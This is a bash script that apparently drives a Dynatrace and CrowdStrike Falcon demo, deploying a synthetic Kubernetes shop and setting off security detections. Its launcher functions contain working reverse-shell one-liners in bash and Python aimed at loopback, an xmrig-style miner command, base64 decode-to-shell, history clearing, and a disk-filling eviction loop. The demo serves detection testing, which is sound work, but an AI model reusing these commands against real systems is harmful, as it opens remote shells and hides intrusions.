#!/usr/bin/env bash
#
# Demo shop for the Dynatrace + CrowdStrike better-together story. Everything is synthetic and
# stays inside the demo namespace; nothing touches the OpenTelemetry demo (otel-demo).
#
#   up        (needs --node) Create the namespace, secret and pods (shop-api + shop-client), wait until ready
#   status    Show pods, pod UID, node and the last client lines
#   drift     Falcon alerts, no app impact: copy a binary to /tmp and run it once, then a miner-style
#             and a reverse-shell-style command line (Medium drift alert plus High endpoint
#             detections that reach Dynatrace)
#   degrade   App impact, no Falcon alert: checkouts fail and slow down (bounded CPU load, no new file)
#   outage    Security event takes the app down: a dropped binary fills the pod disk, the pod is evicted,
#             and it hits each replacement pod too, for -d seconds (runs in the background; reset stops it)
#   attack    Both: copy a binary to /tmp (Falcon drift alert), burn CPU with it, and launch a miner-style,
#             reverse-shell-style (bash + python), base64-obfuscated and history-clearing command line
#             (High endpoint detections across Impact/C2/Persistence/Defense Evasion)
#   reset     Stop the degradation and remove the copied file
#   down      Delete the namespace
#
# Usage: ./demo.sh <mode> [-d seconds] [-n namespace] [--node nodename] [-y]
#   -d  degrade length in seconds (default 300, max 600)    --node  node to pin shop-api to
#       (required for up: a node covered by your Falcon rule, see kubectl get nodes)

set -euo pipefail
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
ENV_FILE="${SCRIPT_DIR}/.env"
NAMESPACE="security-demo"
NODE=""
DURATION=300
ASSUME_YES=false

usage() { sed -n '2,19p' "$0" | sed 's/^# \{0,1\}//'; exit "${1:-0}"; }
MODE="${1:-}"; [[ -n "$MODE" ]] && shift || usage 1
case "$MODE" in up|status|drift|degrade|burn|attack|outage|__outage_loop|reset|down) ;; -h|--help) usage 0 ;; *) usage 1 ;; esac
while [[ $# -gt 0 ]]; do
  case "$1" in
    -d) DURATION="$2"; shift 2 ;;
    -n) NAMESPACE="$2"; shift 2 ;;
    --node) NODE="$2"; shift 2 ;;
    -y) ASSUME_YES=true; shift ;;
    -h|--help) usage 0 ;;
    *) echo "Unknown option: $1" >&2; usage 1 ;;
  esac
done
[[ "$DURATION" =~ ^[0-9]+$ ]] && (( DURATION <= 600 )) || { echo "-d must be 1..600 seconds" >&2; exit 1; }
command -v kubectl >/dev/null || { echo "kubectl is not installed" >&2; exit 1; }

K() { kubectl -n "$NAMESPACE" "$@"; }
utc() { date -u '+%Y-%m-%dT%H:%M:%SZ'; }
# Name of the live shop-api pod: the newest Running one (skips evicted and terminating pods).
shop_pod() { K get pod -l app=shop-api --field-selector=status.phase=Running --sort-by=.metadata.creationTimestamp -o go-template='{{range .items}}{{if not .metadata.deletionTimestamp}}{{.metadata.name}}{{"\n"}}{{end}}{{end}}' | tail -n1; }
exec_shop() { K exec "$(shop_pod)" -c shop-api -- sh -c "$1"; }
# Miner-style launcher: Falcon raises High endpoint detections (CryptoMiningLin, LinuxScriptCryptoMining)
# that reach Dynatrace. The detection comes from the miner-style text in the sh -c command line (xmrig,
# --donate-level, stratum+tcp, wallet); no miner binary runs. python:3.12-slim has no /bin/busybox, so the
# cp fails and /tmp/xmrig-demo is never created or started; the printed exit code is the cp failure (1), or
# 137 when Falcon kills the sh launcher first. Nothing else depends on it, so ignore the exit code.
miner_launch() {
  exec_shop "cp /bin/busybox /tmp/xmrig-demo && /tmp/xmrig-demo xmrig-demo --donate-level 1 --pool stratum+tcp://127.0.0.1:3333 --user DEMO-WALLET >/dev/null 2>&1; echo \"launched miner-style command (exit \$?)\"" || true
}
# Reverse-shell launcher: Falcon raises a High endpoint detection (BashReverseShell) on the command-line
# text alone, even though it points at the pod's own loopback and never actually connects out.
reverse_shell_launch() {
  exec_shop "bash -c 'exec 3<>/dev/tcp/127.0.0.1/4444; bash -i <&3 >&3 2>&3' >/dev/null 2>&1; echo \"launched reverse-shell-style command (exit \$?)\"" || true
}
# Base64-obfuscated launcher: a classic defense-evasion pattern (decode-and-pipe-to-shell), separate
# from the two above. Payload is harmless (whoami/id), only the delivery shape is attacker-style.
base64_launch() {
  exec_shop "echo d2hvYW1pOyBpZDsgZWNobyBwYXlsb2FkLWV4ZWN1dGVk | base64 -d | sh; echo \"launched base64-obfuscated command (exit \$?)\"" || true
}
# Python reverse-shell launcher: same C2 theme as reverse_shell_launch but a different language/process
# (the well-known pentestmonkey one-liner), pointed at the pod's own loopback on a different port so it
# never actually connects out.
python_reverse_shell_launch() {
  exec_shop "python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"127.0.0.1\",4445));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])' >/dev/null 2>&1; echo \"launched python reverse-shell command (exit \$?)\"" || true
}
# History-clearing launcher: Defense Evasion / Indicator Removal (T1070.003) - an attacker covering
# their tracks. Safe no-op on this pod (no real operator history to lose).
history_clear_launch() {
  exec_shop "history -c 2>/dev/null; unset HISTFILE; cat /dev/null > ~/.bash_history 2>/dev/null; echo \"cleared command history (exit \$?)\"" || true
}

report() {  # print what to check afterwards
  local pod uid node; pod="$(shop_pod)"
  uid="$(K get pod "$pod" -o jsonpath='{.metadata.uid}')"
  node="$(K get pod "$pod" -o jsonpath='{.spec.nodeName}')"
  echo; echo "Started  : $1 (UTC)    Mode: $MODE"
  echo "Node     : ${node}"
  echo "Pod UID  : ${uid}   (Falcon PodId = Dynatrace k8s.pod.uid)"
  echo "Falcon   : detections filter  timestamp:>'$1'   |   NG-SIEM  PodId=${uid} | groupBy([#event_simpleName], function=count())"
}

case "$MODE" in
  up)
    [[ -n "$NODE" ]] || { echo "up needs --node <node name> (a node covered by your Falcon rule; list with: kubectl get nodes)" >&2; exit 1; }
    [[ -f "$ENV_FILE" ]] || { echo "Missing ${ENV_FILE} (copy env.template to .env and fill in DT_ENDPOINT, DT_API_TOKEN, CLUSTER_NAME)" >&2; exit 1; }
    set -a; source "$ENV_FILE"; set +a
    : "${DT_ENDPOINT:?set DT_ENDPOINT in .env}" "${DT_API_TOKEN:?set DT_API_TOKEN in .env}" "${CLUSTER_NAME:?set CLUSTER_NAME in .env}"
    echo "context: $(kubectl config current-context)   namespace: ${NAMESPACE}   node: ${NODE}"
    if [[ "$ASSUME_YES" == false ]]; then read -r -p "Create the demo shop here? [y/N] " a; [[ "$a" =~ ^[Yy]$ ]] || exit 0; fi
    kubectl get namespace "$NAMESPACE" >/dev/null 2>&1 || kubectl create namespace "$NAMESPACE"
    # Dynatrace identifies the cluster by the kube-system namespace UID (k8s.cluster.uid)
    CLUSTER_UID="$(kubectl get namespace kube-system -o jsonpath='{.metadata.uid}')"
    K create secret generic shop-dt-credentials \
      --from-literal=DT_ENDPOINT="${DT_ENDPOINT}" --from-literal=DT_API_TOKEN="${DT_API_TOKEN}" \
      --from-literal=CLUSTER_NAME="${CLUSTER_NAME}" --from-literal=CLUSTER_UID="${CLUSTER_UID}" --dry-run=client -o yaml | K apply -f -
    K create configmap shop-api-code --from-file="${SCRIPT_DIR}/app/app.py" --dry-run=client -o yaml | K apply -f -
    K create configmap shop-client-code --from-file="${SCRIPT_DIR}/app/client.py" --dry-run=client -o yaml | K apply -f -
    sed "s/__NODE__/${NODE}/" "${SCRIPT_DIR}/app/shop.yaml.template" | K apply -f -
    echo "Waiting for shop-api (the first start installs packages, about a minute)..."
    K rollout status deploy/shop-api --timeout=300s
    K rollout status deploy/shop-client --timeout=120s
    "$0" status -n "$NAMESPACE"
    ;;
  status)
    K get pods -o wide
    echo; echo "shop-api pod UID: $(K get pod "$(shop_pod)" -o jsonpath='{.metadata.uid}')"
    echo "last client lines:"; K logs deploy/shop-client --tail=5
    ;;
  drift)
    T="$(utc)"
    exec_shop 'cp /bin/ls /tmp/svc-helper && /tmp/svc-helper /tmp >/dev/null && echo "ran /tmp/svc-helper"'
    miner_launch   # no CPU burn: High findings in Falcon and Dynatrace, with no application impact
    reverse_shell_launch
    base64_launch
    python_reverse_shell_launch
    history_clear_launch
    report "$T"
    ;;
  degrade|burn)
    T="$(utc)"
    exec_shop "nohup timeout ${DURATION} sh -c 'while :; do :; done' >/dev/null 2>&1 & echo \$! > /tmp/burn.pid; echo \"degraded for ${DURATION}s (pid \$!)\""
    report "$T"; echo "Ends    : about ${DURATION}s from start"
    ;;
  attack)
    T="$(utc)"
    exec_shop "cp /bin/sh /tmp/svc-helper && nohup timeout ${DURATION} /tmp/svc-helper -c 'while :; do :; done' >/dev/null 2>&1 & echo \$! > /tmp/burn.pid; echo \"copied and ran /tmp/svc-helper, burning for ${DURATION}s (pid \$!)\""
    miner_launch   # separate from the burn above: Falcon may kill only the launcher; the burn keeps running
    reverse_shell_launch
    base64_launch
    python_reverse_shell_launch
    history_clear_launch
    report "$T"; echo "Ends    : about ${DURATION}s from start"
    ;;
  outage)
    PIDFILE="${TMPDIR:-/tmp}/shop-demo-outage-${NAMESPACE}.pid"; LOG="${TMPDIR:-/tmp}/shop-demo-outage-${NAMESPACE}.log"
    if [[ -f "$PIDFILE" ]] && kill -0 "$(cat "$PIDFILE")" 2>/dev/null; then echo "An outage is already running (pid $(cat "$PIDFILE")). Run ./demo.sh reset first." >&2; exit 1; fi
    T="$(utc)"
    nohup "${SCRIPT_DIR}/$(basename "$0")" __outage_loop -n "$NAMESPACE" -d "$DURATION" >"$LOG" 2>&1 &
    echo $! > "$PIDFILE"
    report "$T"
    echo "Outage  : running in the background for ${DURATION}s (log: tail -f ${LOG}); stop early with ./demo.sh reset"
    echo "Expect  : the pod is evicted within about 20s, then each replacement is hit as soon as it starts"
    ;;
  __outage_loop)
    END=$(( $(date +%s) + DURATION )); LAST=""
    while (( $(date +%s) < END )); do
      P="$(shop_pod)"
      if [[ -n "$P" && "$P" != "$LAST" ]]; then
        if K exec "$P" -c shop-api -- sh -c "cp /bin/sh /tmp/svc-helper && nohup /tmp/svc-helper -c 'dd if=/dev/zero of=/tmp/.cache-blob bs=1M count=450' >/dev/null 2>&1 &" 2>/dev/null; then
          LAST="$P"; echo "$(utc) dropped file in $P"
        fi
      fi
      sleep 3
    done
    echo "$(utc) outage finished"
    ;;
  reset)
    PIDFILE="${TMPDIR:-/tmp}/shop-demo-outage-${NAMESPACE}.pid"
    if [[ -f "$PIDFILE" ]]; then kill "$(cat "$PIDFILE")" 2>/dev/null || true; rm -f "$PIDFILE"; echo "stopped the outage loop"; fi
    kubectl -n "$NAMESPACE" delete pod --field-selector=status.phase=Failed >/dev/null 2>&1 || true
    if [[ -n "$(shop_pod)" ]]; then
      exec_shop 'kill $(cat /tmp/burn.pid 2>/dev/null) 2>/dev/null; rm -f /tmp/svc-helper /tmp/xmrig-demo /tmp/burn.pid; echo "reset done"' || true
    else
      echo "reset done (no running shop-api pod right now; the next one starts clean)"
    fi
    ;;
  down)
    if [[ "$ASSUME_YES" == false ]]; then read -r -p "Delete namespace ${NAMESPACE}? [y/N] " a; [[ "$a" =~ ^[Yy]$ ]] || exit 0; fi
    kubectl delete namespace "$NAMESPACE" --ignore-not-found
    ;;
esac
